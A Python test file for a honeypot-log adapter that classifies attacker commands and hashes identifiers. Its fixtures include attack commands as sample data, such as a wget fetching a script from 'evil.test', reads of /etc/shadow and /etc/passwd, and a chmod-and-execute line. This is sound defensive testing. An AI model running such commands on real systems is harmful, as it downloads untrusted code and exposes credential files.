"""Tests for the real-world dataset adapter and evaluator (offline, no raw data).

Run from the repository root::

    python3 -W error -m unittest discover -s contextcon_demo -p 'test_*.py' -v
"""
from __future__ import annotations

import json
import sys
import unittest
from pathlib import Path

_ROOT = str(Path(__file__).resolve().parents[1])
if _ROOT not in sys.path:
    sys.path.insert(0, _ROOT)

from contextcon_demo.real_dataset_adapter import (  # noqa: E402
    classify_command,
    flypaper_to_events,
    hash_identifier,
    memory_event,
    openssh_to_events,
    salt_fingerprint,
)
from contextcon_demo.real_dataset_eval import run_real_dataset_eval  # noqa: E402


_RAW_IP = "203.0.113.77"
_RAW_USER = "victimuser"
_RAW_PASS = "hunter2-secret"
_RAW_SESSION = "sess-abc-123"


def _session():
    return {
        "session": _RAW_SESSION,
        "sensor": "cowrie",
        "protocol": "ssh",
        "start": "2026-12-08T00:00:00Z",
        "end": "2026-12-08T00:01:00Z",
        "src_ip": _RAW_IP,
        "src_port": 4242,
        "logins": [
            {"t": "2026-12-08T00:00:01Z", "username": _RAW_USER, "password": _RAW_PASS, "success": False},
            {"t": "2026-12-08T00:00:05Z", "username": _RAW_USER, "password": _RAW_PASS, "success": True},
        ],
        "commands": [
            {"t": "2026-12-08T00:00:10Z", "input": "uname -a", "ok": True},
            {"t": "2026-12-08T00:00:12Z", "input": "wget http://evil.test/x.sh", "ok": True},
            {"t": "2026-12-08T00:00:14Z", "input": "cat /etc/shadow", "ok": True},
        ],
        "downloads": [
            {"t": "2026-12-08T00:00:20Z", "sha256": "a" * 64, "dest_path": "/tmp/x"},
        ],
        "uploads": [],
        "tunnels": [
            {"t": "2026-12-08T00:00:30Z", "dst": "mail.example", "dst_port": 993},
        ],
    }


class FlypaperAdapterTests(unittest.TestCase):
    def test_event_mapping(self):
        events, meta = flypaper_to_events([_session()], salt="test-salt", max_events=50)
        kinds = [e["kind"] for e in events]
        self.assertEqual(kinds, ["auth_failure", "login_attempt", "risky_tool_attempt",
                                 "data_export", "risky_tool_attempt", "data_export"])
        self.assertTrue(events[1]["_login_ok"])
        self.assertFalse(events[0]["_login_ok"])
        self.assertTrue(events[2]["_weapon"])
        self.assertEqual(meta["events_emitted"], 6)
        self.assertEqual(meta["dataset"]["kind"], "REAL_WORLD_PUBLIC_DATASET")
        self.assertEqual(meta["raw"]["sessions"], 1)

    def test_returning_ip_uses_login_attempt(self):
        second = _session() | {"session": "sess-2"}
        second["logins"] = [
            {"t": "2026-12-08T00:05:01Z", "username": _RAW_USER, "password": _RAW_PASS, "success": False},
            {"t": "2026-12-08T00:05:05Z", "username": _RAW_USER, "password": _RAW_PASS, "success": True},
        ]
        second["commands"], second["downloads"], second["tunnels"] = [], [], []
        events, _ = flypaper_to_events([_session(), second], salt="s", max_events=50)
        # first session = 6 events; second session: fail (auth_failure) then success (login_attempt)
        self.assertEqual(events[6]["kind"], "auth_failure")
        self.assertEqual(events[7]["kind"], "login_attempt")

    def test_no_raw_identifiers_in_events(self):
        events, meta = flypaper_to_events([_session()], salt="test-salt", max_events=50)
        blob = json.dumps(events) + json.dumps(meta)
        for raw in (_RAW_IP, _RAW_USER, _RAW_PASS, _RAW_SESSION, "evil.test", "/etc/shadow", "uname"):
            self.assertNotIn(raw, blob)
        self.assertTrue(all(len(e["device"]) == 64 for e in events))
        self.assertEqual(meta["privacy"]["raw_identifiers_in_events"], 0)

    def test_memory_event_strips_eval_fields(self):
        events, _ = flypaper_to_events([_session()], salt="s", max_events=10)
        ev = memory_event(events[0])
        self.assertFalse(any(k.startswith("_") for k in ev))
        self.assertEqual(set(ev), {"timestamp", "agent", "kind", "device", "network", "session",
                                   "action_type", "payload"})

    def test_salted_hash_changes_with_salt(self):
        a = hash_identifier("1.2.3.4", domain="device", salt="s1")
        b = hash_identifier("1.2.3.4", domain="device", salt="s2")
        self.assertNotEqual(a, b)
        self.assertEqual(len(a), 64)
        self.assertEqual(a, hash_identifier("1.2.3.4", domain="device", salt="s1"))
        self.assertNotEqual(hash_identifier("1.2.3.4", domain="device", salt="s1"),
                            hash_identifier("1.2.3.4", domain="session", salt="s1"))
        self.assertEqual(len(salt_fingerprint("s1")), 64)

    def test_command_classification(self):
        self.assertIsNone(classify_command("uname -s -v -n -r -m"))
        self.assertIsNone(classify_command("ls -la"))
        self.assertIsNone(classify_command(""))
        self.assertEqual(classify_command("wget http://x/a.sh"), "risky_tool_attempt")
        self.assertEqual(classify_command("chmod 777 /var/.f && /var/.f"), "risky_tool_attempt")
        self.assertEqual(classify_command("/bin/busybox HISILICON"), "risky_tool_attempt")
        self.assertEqual(classify_command("cat /etc/passwd"), "data_export")
        self.assertEqual(classify_command("tar czf /tmp/a.tgz /etc"), "data_export")


class OpenSSHAdapterTests(unittest.TestCase):
    LINES = [
        "Dec 10 06:55:48 LabSZ sshd[24200]: Failed password for invalid user webmaster from 173.234.31.186 port 38926 ssh2",
        "Dec 10 06:55:46 LabSZ sshd[24200]: Invalid user webmaster from 173.234.31.186",
        "Dec 10 07:13:43 LabSZ sshd[24227]: Failed password for root from 5.36.59.76 port 42393 ssh2",
        "Dec 10 09:32:20 LabSZ sshd[24680]: Accepted password for fztu from 119.137.62.142 port 49116 ssh2",
    ]

    def test_parse_and_hash(self):
        events, meta = openssh_to_events(self.LINES, salt="s", year=2026)
        self.assertEqual([e["kind"] for e in events], ["auth_failure", "auth_failure", "new_device"])
        self.assertEqual(meta["raw"]["log_lines"], 4)
        self.assertEqual(meta["raw"]["auth_events_parsed"], 3)
        self.assertEqual(meta["raw"]["accepted_lines"], 1)
        blob = json.dumps(events) + json.dumps(meta)
        for raw in ("173.234.31.186", "5.36.59.76", "119.137.62.142", "webmaster", "root", "fztu"):
            self.assertNotIn(raw, blob)

    def test_eval_end_to_end_sqlite(self):
        # one tiny real-shaped stream through the evaluator (sqlite backend)
        import tempfile
        tmp = tempfile.TemporaryDirectory()
        try:
            p = Path(tmp.name) / "OpenSSH_2k.log"
            p.write_text("\n".join(self.LINES) + "\n", encoding="utf-8")
            res = run_real_dataset_eval(openssh_path=str(p), max_events=10, salt="s",
                                        backend="sqlite", run_id="test")
            d = res["datasets"]["loghub_openssh_2k"]
            self.assertEqual(res["result_label"], "REAL_WORLD_PUBLIC_DATASET")
            self.assertEqual(d["events_total"], 3)
            self.assertEqual(d["baseline_stateless"]["events_blocked"], 0)
            self.assertEqual(d["after_remembered"]["successful_logins"], 1)
            # the only accepted login belongs to a fresh IP -> allowed (no false positive)
            self.assertEqual(d["after_remembered"]["accepted_login_events"][0]["decision"], "allow")
            self.assertTrue(d["ledger"]["chain_valid"])
            blob = json.dumps(res)
            self.assertNotIn("173.234.31.186", blob)
            self.assertNotIn("fztu", blob)
        finally:
            tmp.cleanup()


if __name__ == "__main__":
    unittest.main()
